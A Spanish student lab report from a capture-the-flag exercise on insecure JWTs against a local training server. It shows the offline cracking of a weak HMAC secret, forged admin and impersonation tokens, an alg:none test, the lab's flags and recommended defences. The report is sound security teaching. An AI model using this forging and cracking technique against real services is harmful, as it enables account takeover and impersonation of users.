# Informe — Lab Extra 5: JWT inseguro

**Grupo:** 04 · **Integrantes:** [INTEGRANTES.md](INTEGRANTES.md) · **Fecha:** 2026-12-21

**Declaración de uso de IA:** Se utilizó un asistente de IA (Gemini) para implementar las 4 funciones de [jwt_tool.py](jwt_tool.py), ejecutar las pruebas contra `labs/labextra5-jwt/objetivo/server.py` (puerto local `18351`) y redactar este informe y [research.md](research.md). Todo resultado fue verificado contra las respuestas HTTP reales del servidor, incluyendo el control de sanidad (`403`/`401`), la prueba de `alg:none` (`401`) y la validación SHA-256 de las 3 flags contra `labs/labextra5-jwt/retos.manifest` (`3/3`). La revisión y los commits corresponden al grupo.

---

## 1. Anatomía del token real (R1)

Salida cruda en `evidencia/salidas/01-login-y-decodificar.txt` (`GET /login?user=diego&pass=diego123`):

```text
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkaWVnbyIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzk3ODkyNTMzLCJleHAiOjE3OTc4OTYxMzMsIm5vdGFfaW50ZXJuYSI6ImRlcGxveS10YWcgRkxBR3tqd3Rfc29sb19iYXNlNjR9In0.IYXPDnBZAHKqLTKMC4K_lgmUo_SzfPSdmG4aM52u_LY
```

Decodificado con `jwt_tool.py decodificar <token>`:

```json
HEADER: {
  "alg": "HS256",
  "typ": "JWT"
}
PAYLOAD: {
  "sub": "diego",
  "role": "user",
  "iat": 1797892533,
  "exp": 1797896133,
  "nota_interna": "deploy-tag FLAG{jwt_solo_base64}"
}
```

- **Claim problemático (R1):** `nota_interna` expone `FLAG{jwt_solo_base64}` en claro porque el payload solo está codificado en `base64url`, nunca cifrado.

---

## 2. Crack offline del secreto

- **El oráculo en una oración:** teniendo un JWT válido (`header.payload.firma`), cada candidato se prueba recalculando `HMAC-SHA256(candidato, "header.payload")` localmente y comparando contra `firma`, sin enviar ninguna petición al servidor.
- **Implementación (`firma_es_valida` en [jwt_tool.py](jwt_tool.py)):**
  ```python
  def firma_es_valida(token: str, secreto: bytes) -> bool:
      try:
          cab, pay, fir = token.split(".")
      except ValueError:
          return False
      esperada = b64url(hmac.new(secreto, f"{cab}.{pay}".encode(), hashlib.sha256).digest())
      return hmac.compare_digest(fir, esperada)
  ```
- **Resultado** (`evidencia/salidas/02-crackear-secreto.txt`): secreto encontrado **`mate123`** en el intento **#11** de **31 palabras** (`0.0982s` incluyendo arranque del subproceso Python).
- **Con un secreto de 32 bytes aleatorios (256 bits):** un ataque de diccionario o fuerza bruta offline se vuelve computacionalmente inviable (espacio de `2²⁵⁶` claves).

---

## 3. Las dos forjas

### R2 — Escalada vertical (`role=admin`)
Salida cruda en `evidencia/salidas/03-forja-r2-admin.txt`:

- **Token forjado (`jwt_tool.py forjar mate123 --sub diego --role admin`):**
  ```text
  eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJkaWVnbyIsInJvbGUiOiJhZG1pbiIsImlhdCI6MTc5Nzg5MjUzNCwiZXhwIjoxNzk3ODk2MTM0fQ.Q19u-ix6HvmETd3QqUHvib9Do7vTESI03bAUp43xqGk
  ```
- **Respuesta `GET /admin`:** `HTTP 200` — `{"panel": "admin", "auditoria": "FLAG{jwt_forjado_admin}"}`
- **Diff conceptual:** se cambió `"role": "user"` → `"role": "admin"` (se omitió `nota_interna`, no requerida por `/admin`), se actualizaron `iat`/`exp` y se volvió a firmar con `mate123`.

### R3 — Suplantación horizontal (`sub=maria`)
Salida cruda en `evidencia/salidas/04-forja-r3-maria.txt`:

- **Token forjado (`jwt_tool.py forjar mate123 --sub maria --role user`):**
  ```text
  eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJtYXJpYSIsInJvbGUiOiJ1c2VyIiwiaWF0IjoxNzk3ODkyNTM0LCJleHAiOjE3OTc4OTYxMzR9.POBxHA69WfGIHRCBBeqGkb1NoSZVM37J0XzYwViZGE8
  ```
- **Respuesta `GET /perfil`:** `HTTP 200` — `{"usuario": "maria", "role": "user", "datos": "Legajo 1007 — Finanzas. Nota confidencial: FLAG{jwt_suplantacion_idor}"}`
- **Por qué es un IDOR sin `?id=`:** `/perfil` no consulta una sesión en servidor sino el identificador `sub` que viene dentro del token. Al poder firmar un `sub` arbitrario (`maria`), se accede directamente a los datos de otro usuario.

---

## 4. Control de sanidad

Salida cruda en `evidencia/salidas/05-sanidad-y-alg-none.txt`:

```text
(a) Token real de diego en /admin -> HTTP 403: {"error": "solo administradores"}
(b) Token forjado con 1 char alterado en firma -> HTTP 401: {"error": "token invalido o expirado"}
(c) Token alg:none con firma vacia -> HTTP 401: {"error": "token invalido o expirado"}
```

El servidor sí verifica correctamente la firma HMAC y el rol cuando la firma es inválida o el rol es insuficiente.

---

## 5. Preguntas P1–P5

- **P1. Integridad vs. confidencialidad:**
  - *Integridad:* garantiza que el token no fue modificado sin conocer el secreto. PhantomCorp la **tenía en teoría**, pero quedó rota en la práctica por usar un secreto débil (`mate123`).
  - *Confidencialidad:* garantiza que nadie lea el contenido. PhantomCorp **creía tenerla**, pero un JWS/JWT firmado viaja en `base64url` en claro (R1).

- **P2. Crack offline vs. fuerza bruta contra `/login`:**
  En `/login` cada intento pasa por el servidor, que puede aplicar *rate limiting*, *lockout*, CAPTCHAs, monitoreo y alertas en logs. En un crack **offline** de JWT HMAC, el atacante obtiene **un único token válido** y prueba millones de secretos localmente contra la firma: cero tráfico de red, cero logs, cero bloqueo de cuenta y velocidad limitada solo por CPU/GPU.

- **P3. IDOR en el claim:**
  Cuando la identidad reside únicamente en un claim (`sub`) del token, el servidor confía en ese valor para buscar los datos del usuario. Si quien ataca puede modificar y re-firmar `sub` (por secreto débil o falla de verificación), el parámetro de acceso directo (`?id=maria` en una URL tradicional) simplemente se mudó al payload del JWT.

- **P4. Prueba con `"alg":"none"`:**
  Se envió un token con `{"alg":"none","typ":"JWT"}` y firma vacía a `/admin`; el servidor **lo rechazó con `HTTP 401`** (`evidencia/salidas/05-sanidad-y-alg-none.txt`). ¿Por qué? Porque `verificar()` en `objetivo/server.py` ignora el campo `alg` del header y siempre recalcula HMAC-SHA256 con `SECRETO`. Un servidor correcto debe **fijar (*pinnear*) explícitamente la lista blanca de algoritmos aceptados** en la verificación y nunca confiar en el `alg` enviado por el cliente.

- **P5. Defensas en orden de prioridad:**
  1. **Secreto criptográficamente fuerte** (≥ 32 bytes aleatorios) — bloquea crackeo offline, **R2** y **R3**.
  2. **Algoritmo asimétrico (`RS256`/`EdDSA`)** con `alg` pinneado — el servidor de auth firma con clave privada y las APIs solo verifican con pública; impide crack offline por secreto compartido y evita falsificación si cae un microservicio verificador (**R2**, **R3**, `alg:none`).
  3. **Claims mínimos (cero secretos en payload)** — cierra **R1** (la firma no cifra).
  4. **Expiración corta (`exp`) + validación de `iss`/`aud`/`nbf`** — acota la ventana de robo y evita reutilización entre servicios.
  5. **Rotación de claves (`kid` controlado / JWKS)** y **revocación** (lista de `jti` o refresh tokens opacos) — permite responder a compromisos sin esperar al vencimiento natural.

---

## 6. Evidencia de progreso

| Reto | Flag | Verificación SHA-256 vs `retos.manifest` |
|---|---|---|
| **R1** | `FLAG{jwt_solo_base64}` | OK |
| **R2** | `FLAG{jwt_forjado_admin}` | OK |
| **R3** | `FLAG{jwt_suplantacion_idor}` | OK |

`./ctf status extra5` no se ejecutó en este entorno porque Windows no dispone de `bash` operativo en esta terminal para correr `./ctf`; las 3 flags fueron verificadas por SHA-256 contra `labs/labextra5-jwt/retos.manifest` (`3/3`). Evidencia completa en `evidencia/comandos.txt` y `evidencia/salidas/`.
